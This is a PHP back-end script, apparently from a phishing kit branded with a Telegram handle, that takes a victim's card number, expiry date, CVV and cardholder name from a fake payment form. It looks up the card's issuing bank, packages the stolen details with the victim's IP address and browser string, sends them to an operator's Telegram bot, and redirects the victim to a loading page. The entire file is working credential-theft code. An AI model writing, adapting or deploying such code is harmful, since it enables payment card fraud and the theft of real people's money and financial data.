<?php
/*

██████╗  █████╗ ██╗  ██╗███████╗██████╗ 
██╔══██╗██╔══██╗██║ ██╔╝██╔════╝██╔══██╗
██████╔╝███████║█████╔╝ █████╗  ██████╔╝
██╔══██╗██╔══██║██╔═██╗ ██╔══╝  ██╔══██╗
██████╔╝██║  ██║██║  ██╗███████╗██║  ██║
╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝ https://t.me/BAK34_TMW
                                                                                              
*/


include '../bak3r.php';

$cardNumber = $_POST['cardnum'];
$month = $_POST['emonth'];
$year = $_POST['eyear'];
$cvv = $_POST['cvc'];
$name = $_POST['cardholdername'];

// Ensure the card number is provided
if (empty($cardNumber)) {
    die("Card number is required.");
}

// Extract the BIN from the card number
$bin = substr(str_replace(' ', '', $cardNumber), 0, 6);
$url = "https://data.handyapi.com/bin/" . $bin; // Using the new API URL
$options = [
    "http" => [
        "method" => "GET"
        // Removed the Referer header
    ]
];
$context = stream_context_create($options);
$response = @file_get_contents($url, false, $context);

// Check if the API request was successful
if ($response === FALSE) {
    die("Error fetching BIN information.");
}

$data = @json_decode($response, true);

// Check if the response indicates success
if ($data && isset($data['Status']) && $data['Status'] === "SUCCESS") {
    $bin_bank = $data['Issuer'];
    $bin_type = $data['Type'];
    $bin_brand = $data['Scheme'];
} else {
    // Default values if the BIN lookup fails
    $bin_bank = "Unknown bank";
    $bin_type = "Unknown type";
    $bin_brand = "Unknown brand";
}

// Construct the message to send to Telegram
$messages = "ㅤㅤㅤ[🔥] 𝑶𝑵𝑬 𝕭𝖞 @BAK34_TMW [🔥] ㅤㅤㅤ\n\n💳𝑵𝒂𝒎𝒆: $name\n💳𝑪𝒂𝒓𝒅 𝑵𝒖𝒎𝒃𝒆𝒓: $cardNumber\n💳𝑫𝒂𝒕𝒆: $month/$year\n💳𝑪𝑽𝑽: $cvv\n\n🍓 Banque : " . $bin_bank . "\n🍓 Niveau de la carte : " . $bin_brand . "\n🍓 Type de carte : " . $bin_type . "\n\n🗑𝓐𝓭𝓻𝓮𝓼𝓼𝓮 𝓘𝓟 : " . $_SERVER['REMOTE_ADDR'] . "\n🛒𝑼𝒔𝒆𝒓 𝑨𝒈𝒆𝒏𝒕 : " . $_SERVER['HTTP_USER_AGENT'] . "";

$data = array(
    'chat_id' => $chatid,
    'text' => $messages
);

$options = array(
    'http' => array(
        'header' => "Content-type: application/x-www-form-urlencoded\r\n",
        'method' => 'POST',
        'content' => http_build_query($data)
    )
);

$context = stream_context_create($options);
$result = file_get_contents("https://api.telegram.org/bot$token/sendMessage", false, $context);

header("Location: ../loading.php");
exit; // Ensure no further code is executed after redirect
?>